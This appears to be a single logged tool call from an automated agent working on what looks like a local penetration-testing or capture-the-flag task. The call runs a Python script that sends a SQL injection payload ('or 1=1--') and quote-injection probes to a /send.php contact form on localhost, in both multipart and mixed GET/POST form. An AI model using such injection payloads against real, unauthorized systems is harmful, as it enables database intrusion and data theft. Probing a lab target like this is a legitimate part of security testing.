# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client\n# multipart 提交\ndef multipart(fields):\n    boundary='----WebKitFormBoundaryX'\n    body=''\n    for k,v in fields.items():\n        body += '--%s\\r\\nContent-Disposition: form-data; name=\"%s\"\\r\\n\\r\\n%s\\r\\n' % (boundary,k,v)\n    body += '--%s--\\r\\n' % boundary\n    return body, 'multipart/form-data; boundary=%s' % boundary\nimport urllib.parse\nc=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\nb,ct=multipart({'email':'a@b.com','fullname':\"test' or 1=1-- \",'phone':'123','subject':'t'})\nc.request('POST','/send.php',b,{'Content-Type':ct})\nr=c.getresponse(); body=r.read().decode(errors='replace'); c.close()\nprint('multipart', r.status, len(body), 'sent' if 'Contact sent successfully' in body else 'diff')\n# 也尝试 GET 参数与 POST 同名叠加\nfor extra_q in ['?fullname=GETINJ\\'','?email=GETINJ\\'']:\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    b=urllib.parse.urlencode({'email':'a@b.com','fullname':'POSTMARK','phone':'123','subject':'t'})\n    c.request('POST','/send.php'+extra_q,b,{'Content-Type':'application/x-www-form-urlencoded'})\n    r=c.getresponse(); body=r.read().decode(errors='replace'); c.close()\n    print(extra_q, r.status, 'GETINJ' in body)\nPY"},"identifier":"multipart_and_getpost_mix"}
```

